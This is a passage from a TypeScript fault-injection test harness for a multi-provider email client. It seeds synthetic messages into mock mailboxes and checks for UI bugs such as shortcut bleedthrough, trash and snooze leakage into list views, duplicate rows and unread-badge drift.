    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: graphMb.providerKind,
      email: graphMb.email,
      mailbox: "INBOX",
      rawBase64: rawArchive.toString("base64"),
    });

    const rawTrash = buildMimeMessage({
      from: `Legal Hold <legal-wave86-${ts}@example.test>`,
      to: [graphMb.email],
      subject: modalTrashVictimSubject,
      date: new Date(Date.now() - 1_000),
      messageId: `<wave86-modal-trash-${ts}@example.test>`,
      textBody: "Trashed message that must NOT be permanently deleted when pressing Backspace inside ShortcutsHelp modal.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: graphMb.providerKind,
      email: graphMb.email,
      mailbox: "INBOX",
      rawBase64: rawTrash.toString("base64"),
    });
    return `archiveVictim=${modalArchiveVictimSubject} trashVictim=${modalTrashVictimSubject}`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave86-modal-shortcuts", `${gmailMb.accountId}+${graphMb.accountId}`, "ui-modal-shortcut-bleedthrough", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      composerOpened: boolean;
      composerVictimLabelsAfter: string[];
      composerVictimTrashed: boolean;
      helpModalOpenedOnInbox: boolean;
      modalArchiveVictimLabelsAfter: string[];
      modalArchiveVictimArchived: boolean;
      modalTrashVictimMovedToTrash: boolean;
      helpModalOpenedOnTrash: boolean;
      modalTrashVictimStillInDb: boolean;
      modalTrashVictimLabelsAfter: string[];
      modalTrashVictimPermanentlyDeleted: boolean;
    }>(ep.adminUrl, "/fault/ui-wave86-modal-shortcuts", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      composerVictimSubject,
      modalArchiveVictimSubject,
      modalTrashVictimSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave86-modal-shortcuts", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      composerVictimSubject,
      modalArchiveVictimSubject,
      modalTrashVictimSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      composerOpened: uiRes.composerOpened,
      composerVictimLabelsAfter: uiRes.composerVictimLabelsAfter,
      composerVictimTrashed: uiRes.composerVictimTrashed,
      helpModalOpenedOnInbox: uiRes.helpModalOpenedOnInbox,
      modalArchiveVictimLabelsAfter: uiRes.modalArchiveVictimLabelsAfter,
      modalArchiveVictimArchived: uiRes.modalArchiveVictimArchived,
      modalTrashVictimMovedToTrash: uiRes.modalTrashVictimMovedToTrash,
      helpModalOpenedOnTrash: uiRes.helpModalOpenedOnTrash,
      modalTrashVictimStillInDb: uiRes.modalTrashVictimStillInDb,
      modalTrashVictimLabelsAfter: uiRes.modalTrashVictimLabelsAfter,
      modalTrashVictimPermanentlyDeleted: uiRes.modalTrashVictimPermanentlyDeleted,
    });

    return `ok=${uiRes.ok} composerTrashed=${uiRes.composerVictimTrashed} modalArchived=${uiRes.modalArchiveVictimArchived} modalPermDeleted=${uiRes.modalTrashVictimPermanentlyDeleted}`;
  });
}

/**
 * Wave 87: Per-Account Mail List (`getThreadsForAccount`) Trash/Spam/Snooze Leakage,
 * Duplicate Row Explosion on Same-Second Multi-Message Threads, and Starred Badge Drift.
 *
 * Targets `src/services/db/threads.ts:35-65` and `src/services/db/threads.ts:258-265`:
 * - Part A (`gmail-1` All Mail): Verifies trashed, spammed, and snoozed threads do NOT
 *   leak into per-account All Mail, and a same-second 2-message thread renders once (not twice).
 * - Part B (`gmail-1` Starred + Sidebar badge): Verifies starred+trashed and starred+spammed
 *   threads do NOT leak into per-account Starred view or inflate the Sidebar Starred badge.
 */
async function runWave87UiAccountListLeakAndDuplicateRows(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const ts = Date.now();
  const gmailMb = manifest.mailboxes.find((m) => m.accountId === "gmail-1");
  if (!gmailMb) return;

  const starredTrashSubject = `Wave87StarredTrash-${ts}`;
  const starredSpamSubject = `Wave87StarredSpam-${ts}`;
  const snoozedSubject = `Wave87Snoozed-${ts}`;
  const sameSecondDupSubject = `Wave87SameSecondDup-${ts}`;

  await safeAttack("wave87-inject", gmailMb.accountId, "gmail-inject-wave87-threads", async () => {
    const raw1 = buildMimeMessage({
      from: `Billing <billing-w87-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: starredTrashSubject,
      date: new Date(Date.now() - 5_000),
      messageId: `<wave87-starred-trash-${ts}@example.test>`,
      textBody: "Message to be starred and then trashed; must not leak into All Mail or Starred.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw1.toString("base64"),
    });

    const raw2 = buildMimeMessage({
      from: `Promo <promo-w87-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: starredSpamSubject,
      date: new Date(Date.now() - 4_000),
      messageId: `<wave87-starred-spam-${ts}@example.test>`,
      textBody: "Message to be starred and then reported as spam; must not leak into All Mail or Starred.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw2.toString("base64"),
    });

    const raw3 = buildMimeMessage({
      from: `Reminder <remind-w87-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: snoozedSubject,
      date: new Date(Date.now() - 3_000),
      messageId: `<wave87-snoozed-${ts}@example.test>`,
      textBody: "Message to be snoozed; must not leak into All Mail.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw3.toString("base64"),
    });

    // Two messages in the same thread with the exact same timestamp (to the second)
    const sameSecondDate = new Date(Math.floor((Date.now() - 2_000) / 1000) * 1000);
    const dupMsgId1 = `<wave87-dup-1-${ts}@example.test>`;
    const raw4a = buildMimeMessage({
      from: `Alert Bot <bot-w87-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: sameSecondDupSubject,
      date: sameSecondDate,
      messageId: dupMsgId1,
      textBody: "First message in same-second thread.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw4a.toString("base64"),
    });

    const raw4b = buildMimeMessage({
      from: `Alert Bot <bot-w87-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: sameSecondDupSubject,
      date: sameSecondDate,
      messageId: `<wave87-dup-2-${ts}@example.test>`,
      inReplyTo: dupMsgId1,
      references: [dupMsgId1],
      textBody: "Second message in same-second thread (exact same timestamp).",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw4b.toString("base64"),
    });

    return `injected=5 (4 threads)`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave87-account-list-leak", gmailMb.accountId, "ui-account-list-leak-and-dup-rows", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      starredTrashHasBothLabels: boolean;
      starredSpamHasBothLabels: boolean;
      snoozedIsMarkedSnoozed: boolean;
      sameSecondThreadMsgCount: number;
      allMailShowsTrashed: boolean;
      allMailShowsSpammed: boolean;
      allMailShowsSnoozed: boolean;
      allMailSameSecondRowCount: number;
      starredShowsTrashed: boolean;
      starredShowsSpammed: boolean;
      starredBadgeDelta: number;
    }>(ep.adminUrl, "/fault/ui-wave87-account-list-leak", {
      accountId: gmailMb.accountId,
      email: gmailMb.email,
      starredTrashSubject,
      starredSpamSubject,
      snoozedSubject,
      sameSecondDupSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave87-account-list-leak", {
      accountId: gmailMb.accountId,
      email: gmailMb.email,
      starredTrashSubject,
      starredSpamSubject,
      snoozedSubject,
      sameSecondDupSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      starredTrashHasBothLabels: uiRes.starredTrashHasBothLabels,
      starredSpamHasBothLabels: uiRes.starredSpamHasBothLabels,
      snoozedIsMarkedSnoozed: uiRes.snoozedIsMarkedSnoozed,
      sameSecondThreadMsgCount: uiRes.sameSecondThreadMsgCount,
      allMailShowsTrashed: uiRes.allMailShowsTrashed,
      allMailShowsSpammed: uiRes.allMailShowsSpammed,
      allMailShowsSnoozed: uiRes.allMailShowsSnoozed,
      allMailSameSecondRowCount: uiRes.allMailSameSecondRowCount,
      starredShowsTrashed: uiRes.starredShowsTrashed,
      starredShowsSpammed: uiRes.starredShowsSpammed,
      starredBadgeDelta: uiRes.starredBadgeDelta,
    });

    return `ok=${uiRes.ok} allMailLeak(trash=${uiRes.allMailShowsTrashed},spam=${uiRes.allMailShowsSpammed},snooze=${uiRes.allMailShowsSnoozed}) dupRows=${uiRes.allMailSameSecondRowCount} starredLeak(trash=${uiRes.starredShowsTrashed},spam=${uiRes.starredShowsSpammed}) badgeDelta=${uiRes.starredBadgeDelta}`;
  });
}

/**
 * Wave 88: Snoozed Thread Trash / Report Spam / Archive State Corruption,
 * Sidebar Snoozed Badge Drift, and Snoozed-View Persistence.
 *
 * Targets:
 * - `src/services/emailActions.ts:213-228` & `311-331`: `applyLocalDbUpdate` for
 *   `archive`, `trash`, and `spam` never clears `is_snoozed = 0, snooze_until = NULL`
 *   or deletes `'SNOOZED'` from `thread_labels`.
 * - `src/services/db/threads.ts:250-257`: `getSnoozedCount` counts all `is_snoozed = 1`
 *   threads without excluding `TRASH`/`SPAM`.
 * - `src/services/snooze/snoozeManager.ts:10-48`: `checkSnoozedThreads` re-adds `'INBOX'`
 *   to any `is_snoozed = 1 AND snooze_until <= now` thread even if it was trashed, spammed,
 *   or archived.
 */
async function runWave88UiSnoozedActionCorruption(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const ts = Date.now();
  const gmailMb = manifest.mailboxes.find((m) => m.accountId === "gmail-1");
  if (!gmailMb) return;

  const snoozeTrashSubject = `Wave88SnoozeTrash-${ts}`;
  const snoozeSpamSubject = `Wave88SnoozeSpam-${ts}`;
  const snoozeArchiveSubject = `Wave88SnoozeArchive-${ts}`;

  await safeAttack("wave88-inject", gmailMb.accountId, "gmail-inject-wave88-threads", async () => {
    const raw1 = buildMimeMessage({
      from: `Invoice <invoice-w88-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: snoozeTrashSubject,
      date: new Date(Date.now() - 4_000),
      messageId: `<wave88-snooze-trash-${ts}@example.test>`,
      textBody: "Message to be snoozed and then trashed from Snoozed view.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw1.toString("base64"),
    });

    const raw2 = buildMimeMessage({
      from: `Offers <offers-w88-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: snoozeSpamSubject,
      date: new Date(Date.now() - 3_000),
      messageId: `<wave88-snooze-spam-${ts}@example.test>`,
      textBody: "Message to be snoozed and then reported as spam from Snoozed view.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw2.toString("base64"),
    });

    const raw3 = buildMimeMessage({
      from: `Digest <digest-w88-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: snoozeArchiveSubject,
      date: new Date(Date.now() - 2_000),
      messageId: `<wave88-snooze-archive-${ts}@example.test>`,
      textBody: "Message to be snoozed and then archived from Snoozed view.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw3.toString("base64"),
    });

    return `injected=3`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave88-snoozed-action-corruption", gmailMb.accountId, "ui-snoozed-trash-spam-archive", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      allThreeSnoozedInitially: boolean;
      snoozedBadgeDeltaAfterSnooze: number;
      trashedHasTrashLabel: boolean;
      trashedStillIsSnoozed: boolean;
      trashedStillHasSnoozedLabel: boolean;
      spammedHasSpamLabel: boolean;
      spammedStillIsSnoozed: boolean;
      spammedStillHasSnoozedLabel: boolean;
      archivedStillIsSnoozed: boolean;
      archivedStillHasSnoozedLabel: boolean;
      snoozedViewStillShowsTrashed: boolean;
      snoozedViewStillShowsSpammed: boolean;
      snoozedViewStillShowsArchived: boolean;
      snoozedBadgeDeltaAfterActions: number;
    }>(ep.adminUrl, "/fault/ui-wave88-snoozed-action-corruption", {
      accountId: gmailMb.accountId,
      email: gmailMb.email,
      snoozeTrashSubject,
      snoozeSpamSubject,
      snoozeArchiveSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave88-snoozed-action-corruption", {
      accountId: gmailMb.accountId,
      email: gmailMb.email,
      snoozeTrashSubject,
      snoozeSpamSubject,
      snoozeArchiveSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      allThreeSnoozedInitially: uiRes.allThreeSnoozedInitially,
      snoozedBadgeDeltaAfterSnooze: uiRes.snoozedBadgeDeltaAfterSnooze,
      trashedHasTrashLabel: uiRes.trashedHasTrashLabel,
      trashedStillIsSnoozed: uiRes.trashedStillIsSnoozed,
      trashedStillHasSnoozedLabel: uiRes.trashedStillHasSnoozedLabel,
      spammedHasSpamLabel: uiRes.spammedHasSpamLabel,
      spammedStillIsSnoozed: uiRes.spammedStillIsSnoozed,
      spammedStillHasSnoozedLabel: uiRes.spammedStillHasSnoozedLabel,
      archivedStillIsSnoozed: uiRes.archivedStillIsSnoozed,
      archivedStillHasSnoozedLabel: uiRes.archivedStillHasSnoozedLabel,
      snoozedViewStillShowsTrashed: uiRes.snoozedViewStillShowsTrashed,
      snoozedViewStillShowsSpammed: uiRes.snoozedViewStillShowsSpammed,
      snoozedViewStillShowsArchived: uiRes.snoozedViewStillShowsArchived,
      snoozedBadgeDeltaAfterActions: uiRes.snoozedBadgeDeltaAfterActions,
    });

    return `ok=${uiRes.ok} trashSnoozed=${uiRes.trashedStillIsSnoozed}/${uiRes.trashedStillHasSnoozedLabel} spamSnoozed=${uiRes.spammedStillIsSnoozed}/${uiRes.spammedStillHasSnoozedLabel} archSnoozed=${uiRes.archivedStillIsSnoozed}/${uiRes.archivedStillHasSnoozedLabel} archStillInView=${uiRes.snoozedViewStillShowsArchived} badgeDeltaAfter=${uiRes.snoozedBadgeDeltaAfterActions}`;
  });
}

/**
 * Wave 89: Non-Mail Route Global Keyboard Shortcut Bleedthrough
 * (Settings / Tasks -> Route Hijacking + Silent Mass Inbox Destruction).
 *
 * Targets `src/hooks/useKeyboardShortcuts.ts:118-242` and `src/stores/threadStore.ts:47-58`:
 * - Part A (`gmail-1` on Settings): Pressing `ArrowDown` on `/settings/*` must NOT hijack
 *   navigation out of Settings into a mail thread.
 * - Part B (`gmail-1` on Tasks): Pressing `Ctrl+A` then `Backspace` on `/tasks` must NOT
 *   invisibly select and trash background Gmail Inbox threads.
 * - Part C (`msgraph-1` on Settings): Pressing `Ctrl+A` then `e` on `/settings/*` must NOT
 *   invisibly select and archive background MS Graph Inbox threads.
 */
async function runWave89UiNonMailShortcutBleedthrough(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const ts = Date.now();
  const gmailMb = manifest.mailboxes.find((m) => m.accountId === "gmail-1");
  const graphMb = manifest.mailboxes.find((m) => m.accountId === "graph-1");
  if (!gmailMb || !graphMb) return;

  const gmailVictimSubjectA = `Wave89GmailVictimA-${ts}`;
  const gmailVictimSubjectB = `Wave89GmailVictimB-${ts}`;
  const graphVictimSubject = `Wave89GraphVictim-${ts}`;

  await safeAttack("wave89-inject", gmailMb.accountId, "gmail-inject-wave89-victims", async () => {
    const rawA = buildMimeMessage({
      from: `Finance <finance-w89-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: gmailVictimSubjectA,
      date: new Date(Date.now() - 4_000),
      messageId: `<wave89-gmail-victim-a-${ts}@example.test>`,
      textBody: "Important inbox message A that must NOT be trashed when pressing Ctrl+A + Backspace on /tasks.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: rawA.toString("base64"),
    });

    const rawB = buildMimeMessage({
      from: `Legal <legal-w89-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: gmailVictimSubjectB,
      date: new Date(Date.now() - 3_000),
      messageId: `<wave89-gmail-victim-b-${ts}@example.test>`,
      textBody: "Important inbox message B that must NOT be trashed when pressing Ctrl+A + Backspace on /tasks.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: rawB.toString("base64"),
    });

    return `injected=2`;
  });

  await safeAttack("wave89-inject", graphMb.accountId, "msgraph-inject-wave89-victim", async () => {
    const rawG = buildMimeMessage({
      from: `CEO <ceo-w89-${ts}@example.test>`,
      to: [graphMb.email],
      subject: graphVictimSubject,
      date: new Date(Date.now() - 2_000),
      messageId: `<wave89-graph-victim-${ts}@example.test>`,
      textBody: "Important MS Graph inbox message that must NOT be archived when pressing Ctrl+A + e on /settings.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: graphMb.providerKind,
      email: graphMb.email,
      mailbox: "INBOX",
      rawBase64: rawG.toString("base64"),
    });

    return `injected=1`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave89-nonmail-shortcuts", `${gmailMb.accountId}+${graphMb.accountId}`, "ui-nonmail-shortcut-bleedthrough", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      settingsOpened: boolean;
      settingsHashBeforeArrowDown: string;
      settingsHashAfterArrowDown: string;
      settingsHijackedToMail: boolean;
      tasksOpened: boolean;
      gmailVictimALabelsAfter: string[];
      gmailVictimBLabelsAfter: string[];
      gmailVictimsTrashedFromTasks: boolean;
      graphSettingsOpened: boolean;
      graphVictimLabelsAfter: string[];
      graphVictimArchivedFromSettings: boolean;
    }>(ep.adminUrl, "/fault/ui-wave89-nonmail-shortcuts", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      gmailVictimSubjectA,
      gmailVictimSubjectB,
      graphVictimSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave89-nonmail-shortcuts", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      gmailVictimSubjectA,
      gmailVictimSubjectB,
      graphVictimSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      settingsOpened: uiRes.settingsOpened,
      settingsHashBeforeArrowDown: uiRes.settingsHashBeforeArrowDown,
      settingsHashAfterArrowDown: uiRes.settingsHashAfterArrowDown,
      settingsHijackedToMail: uiRes.settingsHijackedToMail,
      tasksOpened: uiRes.tasksOpened,
      gmailVictimALabelsAfter: uiRes.gmailVictimALabelsAfter,
      gmailVictimBLabelsAfter: uiRes.gmailVictimBLabelsAfter,
      gmailVictimsTrashedFromTasks: uiRes.gmailVictimsTrashedFromTasks,
      graphSettingsOpened: uiRes.graphSettingsOpened,
      graphVictimLabelsAfter: uiRes.graphVictimLabelsAfter,
      graphVictimArchivedFromSettings: uiRes.graphVictimArchivedFromSettings,
    });

    return `ok=${uiRes.ok} settingsHijacked=${uiRes.settingsHijackedToMail} tasksMassTrash=${uiRes.gmailVictimsTrashedFromTasks} settingsMassArchive=${uiRes.graphVictimArchivedFromSettings}`;
  });
}

/**
 * Wave 90: Inbox Category / Focused / Other Views & Unread Badges Partial-Trash Leakage.
 *
 * Targets `src/services/db/threads.ts` (`getThreadsForCategory`, `getThreadsForLabels`,
 * `getThreadsForOtherInbox`, `getUnreadInboxCountForAccount`, `getUnreadInboxCountsForLabels`,
 * `getUnreadFocusedInboxCount`, `getUnreadOtherInboxCount`) and
 * `src/services/db/threadCategories.ts` (`getCategoryUnreadCounts`):
 *
 * - Delivers a 2-message unread partial-trash thread on `gmail-1`:
 *   msg 1 has `["INBOX", "UNREAD", "CATEGORY_PROMOTIONS"]`, msg 2 (same threadId) has `["TRASH"]`.
 * - Delivers two 2-message unread partial-trash threads on `ews-1`:
 *   1) Focused (`0x1213 = "0"`) in `inbox` + reply in `deleteditems`
 *   2) Other (`0x1213 = "1"`) in `inbox` + reply in `deleteditems`
 * - After real sync, checks whether these hidden partial-trash threads leak into:
 *   - Gmail Sidebar Inbox unread badge & Promotions unread badge
 *   - Gmail Promotions view & Split-Inbox Primary category tab + unread badge
 *   - EWS Focused & Other views + Sidebar Focused & Other unread badges.
 */
async function runWave90UiCategoryAndBadgeTrashLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const ts = Date.now();
  const gmailMb = manifest.mailboxes.find((m) => m.accountId === "gmail-1");
  const ewsMb = manifest.mailboxes.find((m) => m.accountId === "ews-1");
  if (!gmailMb || !ewsMb) return;

  const gmailPromoPartialTrashSubject = `Wave90GmailPromoPartialTrash-${ts}`;
  const ewsFocusedPartialTrashSubject = `Wave90EwsFocusedPartialTrash-${ts}`;
  const ewsOtherPartialTrashSubject = `Wave90EwsOtherPartialTrash-${ts}`;

  // 1. Capture baseline unread badges BEFORE injecting partial-trash threads
  const baselines = await adminFaultJson<{
    ok: boolean;
    error?: string;
    gmailInboxBadge: number;
    gmailPromotionsBadge: number;
    gmailPrimaryTabBadge: number;
    ewsFocusedBadge: number;
    ewsOtherBadge: number;
  }>(ep.adminUrl, "/fault/ui-wave90-baselines", {
    gmailEmail: gmailMb.email,
    ewsEmail: ewsMb.email,
  });

  // 2. Inject Gmail 2-message partial-trash unread thread (msg1: INBOX+UNREAD+CATEGORY_PROMOTIONS, msg2: TRASH)
  await safeAttack("wave90-inject", gmailMb.accountId, "gmail-inject-partial-trash-promo", async () => {
    const auth = { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" };
    const msg1Id = `<wave90-gmail-m1-${ts}@promo.test>`;
    const raw1 = buildMimeMessage({
      from: `Deals <deals-w90-${ts}@promo.test>`,
      to: [gmailMb.email],
      subject: gmailPromoPartialTrashSubject,
      date: new Date(Date.now() - 5_000),
      messageId: msg1Id,
      textBody: "Unread promotional root message in INBOX+CATEGORY_PROMOTIONS.",
    });
    const res1 = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages`, {
      method: "POST",
      headers: auth,
      body: JSON.stringify({
        raw: toBase64Url(raw1),
        labelIds: ["INBOX", "UNREAD", "CATEGORY_PROMOTIONS"],
      }),
    });
    if (!res1.ok) throw new Error(`Gmail insert msg1 failed: HTTP ${res1.status}`);
    const ins1 = (await res1.json()) as { id: string; threadId: string };

    const raw2 = buildMimeMessage({
      from: `Deals <deals-w90-${ts}@promo.test>`,
      to: [gmailMb.email],
      subject: `Re: ${gmailPromoPartialTrashSubject}`,
      date: new Date(Date.now() - 2_000),
      messageId: `<wave90-gmail-m2-${ts}@promo.test>`,
      inReplyTo: msg1Id,
      references: [msg1Id],
      textBody: "Follow-up message in the same thread that was moved to TRASH.",
    });
    const res2 = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages`, {
      method: "POST",
      headers: auth,
      body: JSON.stringify({
        raw: toBase64Url(raw2),
        threadId: ins1.threadId,
        labelIds: ["TRASH"],
      }),
    });
    if (!res2.ok) throw new Error(`Gmail insert msg2 (TRASH) failed: HTTP ${res2.status}`);
    return `threadId=${ins1.threadId}`;
  });

  // 3. Inject EWS Focused & Other partial-trash unread threads
  await safeAttack("wave90-inject", ewsMb.accountId, "ews-inject-partial-trash-focused-and-other", async () => {
    const focusedConvId = `CONV_W90_FOCUSED_${ts}`;
    const focusedMsg1Id = `<wave90-ews-focused-m1-${ts}@corp.test>`;
    await adminFault(ep.adminUrl, "/fault/deliver-exchange-reply", {
      providerKind: "ews",
      email: ewsMb.email,
      folder: "inbox",
      subject: ewsFocusedPartialTrashSubject,
      conversationId: focusedConvId,
      from: `Exec <exec-w90-${ts}@corp.test>`,
      to: [ewsMb.email],
      isRead: false,
      focused: true,
      textBody: "Unread EWS Focused message in INBOX.",
    });
    await adminFault(ep.adminUrl, "/fault/deliver-exchange-reply", {
      providerKind: "ews",
      email: ewsMb.email,
      folder: "deleteditems",
      subject: `Re: ${ewsFocusedPartialTrashSubject}`,
      conversationId: focusedConvId,
      inReplyTo: focusedMsg1Id,
      from: `Exec <exec-w90-${ts}@corp.test>`,
      to: [ewsMb.email],
      isRead: true,
      textBody: "Trashed follow-up message in the same EWS Focused conversation.",
    });

    const otherConvId = `CONV_W90_OTHER_${ts}`;
    const otherMsg1Id = `<wave90-ews-other-m1-${ts}@corp.test>`;
    await adminFault(ep.adminUrl, "/fault/deliver-exchange-reply", {
      providerKind: "ews",
      email: ewsMb.email,
      folder: "inbox",
      subject: ewsOtherPartialTrashSubject,
      conversationId: otherConvId,
      from: `Digest <digest-w90-${ts}@corp.test>`,
      to: [ewsMb.email],
      isRead: false,
      focused: false,
      textBody: "Unread EWS Other message in INBOX.",
    });
    await adminFault(ep.adminUrl, "/fault/deliver-exchange-reply", {
      providerKind: "ews",
      email: ewsMb.email,
      folder: "deleteditems",
      subject: `Re: ${ewsOtherPartialTrashSubject}`,
      conversationId: otherConvId,
      inReplyTo: otherMsg1Id,
      from: `Digest <digest-w90-${ts}@corp.test>`,
      to: [ewsMb.email],
      isRead: true,
      textBody: "Trashed follow-up message in the same EWS Other conversation.",
    });

    return `focusedConv=${focusedConvId} otherConv=${otherConvId}`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave90-category-badge-trash-leak", `${gmailMb.accountId}+${ewsMb.accountId}`, "ui-category-badge-trash-leak", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      gmailPreconditionOk: boolean;
      ewsFocusedPreconditionOk: boolean;
      ewsOtherPreconditionOk: boolean;
      preconditionDebug?: string;
      gmailInboxShowsPartialTrash: boolean;
      gmailInboxBadgeDelta: number;
      gmailPromotionsBadgeDelta: number;
      gmailPromotionsViewShowsPartialTrash: boolean;
      gmailPrimaryTabBadgeDelta: number;
      gmailPrimaryCategoryShowsPartialTrash: boolean;
      ewsFocusedBadgeDelta: number;
      ewsOtherBadgeDelta: number;
      ewsFocusedViewShowsPartialTrash: boolean;
      ewsOtherViewShowsPartialTrash: boolean;
    }>(ep.adminUrl, "/fault/ui-wave90-category-badge-trash-leak", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      gmailPromoPartialTrashSubject,
      ewsFocusedPartialTrashSubject,
      ewsOtherPartialTrashSubject,
      baselineGmailInboxBadge: baselines.gmailInboxBadge,
      baselineGmailPromotionsBadge: baselines.gmailPromotionsBadge,
      baselineGmailPrimaryTabBadge: baselines.gmailPrimaryTabBadge,
      baselineEwsFocusedBadge: baselines.ewsFocusedBadge,
      baselineEwsOtherBadge: baselines.ewsOtherBadge,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave90-category-badge-trash-leak", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      ewsAccountId: ewsMb.accountId,
      ewsEmail: ewsMb.email,
      gmailPromoPartialTrashSubject,
      ewsFocusedPartialTrashSubject,
      ewsOtherPartialTrashSubject,
      ok: baselines.ok && uiRes.ok,
      error: baselines.error ?? uiRes.error ?? null,
      gmailPreconditionOk: uiRes.gmailPreconditionOk,
      ewsFocusedPreconditionOk: uiRes.ewsFocusedPreconditionOk,
      ewsOtherPreconditionOk: uiRes.ewsOtherPreconditionOk,
      preconditionDebug: uiRes.preconditionDebug ?? "",
      gmailInboxShowsPartialTrash: uiRes.gmailInboxShowsPartialTrash,
      gmailInboxBadgeDelta: uiRes.gmailInboxBadgeDelta,
      gmailPromotionsBadgeDelta: uiRes.gmailPromotionsBadgeDelta,
      gmailPromotionsViewShowsPartialTrash: uiRes.gmailPromotionsViewShowsPartialTrash,
      gmailPrimaryTabBadgeDelta: uiRes.gmailPrimaryTabBadgeDelta,
      gmailPrimaryCategoryShowsPartialTrash: uiRes.gmailPrimaryCategoryShowsPartialTrash,
      ewsFocusedBadgeDelta: uiRes.ewsFocusedBadgeDelta,
      ewsOtherBadgeDelta: uiRes.ewsOtherBadgeDelta,
      ewsFocusedViewShowsPartialTrash: uiRes.ewsFocusedViewShowsPartialTrash,
      ewsOtherViewShowsPartialTrash: uiRes.ewsOtherViewShowsPartialTrash,
    });

